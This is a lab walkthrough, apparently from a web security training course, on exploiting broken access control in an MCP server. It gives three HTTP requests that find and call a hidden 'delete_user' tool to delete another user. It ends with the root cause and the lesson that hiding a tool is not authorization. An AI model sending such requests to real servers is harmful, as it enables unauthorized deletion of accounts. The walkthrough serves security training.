\# MCP Broken Access Control: Hidden Tools



\### Lab: Delete another user using an exposed MCP tool.



\*\*Prerequisite:\*\* Log in to your lab account and copy your API key from the \*\*My account\*\* page.



\### 1. Initialize MCP



\*\*Burp Repeater request:\*\*



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-HOST

Content-Type: application/json

Accept: application/json, text/event-stream

Authorization: Bearer YOUR-API-KEY



{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}

```



\*\*Notice:\*\* The response's `instructions` reveal that staff accounts can use:

\- `list\_users`

\- `delete\_user`



\### 2. List available tools



\*\*Burp Repeater request:\*\*



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-HOST

Content-Type: application/json

Accept: application/json, text/event-stream

Authorization: Bearer YOUR-API-KEY



{"jsonrpc":"2.0","id":2,"method":"tools/list"}

```



\*\*Notice:\*\* Neither `list\_users` nor `delete\_user` appears in the response.



\*\*Problem:\*\* The server hides these tools but does not necessarily prevent unauthorized users from calling them.



\### 3. Call the hidden delete\_user tool



\*\*Burp Repeater request:\*\*



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-HOST

Content-Type: application/json

Accept: application/json, text/event-stream

Authorization: Bearer YOUR-API-KEY



{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete\_user","arguments":{"username":"carlos"}}}

```



\### 4. Solve the lab



The server executes `delete\_user` and deletes Carlos.



\*\*Vulnerability:\*\* Broken Access Control (Improper Authorization).



\*\*Root cause:\*\* The server filters the tool list but fails to check the user's role when executing the hidden tool.



\*\*Key lesson:\*\* Hiding a tool is not authorization. Every tool call must enforce server-side permission checks.



\---



\*\*Important replacements:\*\*

\- `YOUR-LAB-HOST` = Your actual lab hostname.

\- `YOUR-API-KEY` = Your API key from My account.

\- Keep the same API key in all three requests.

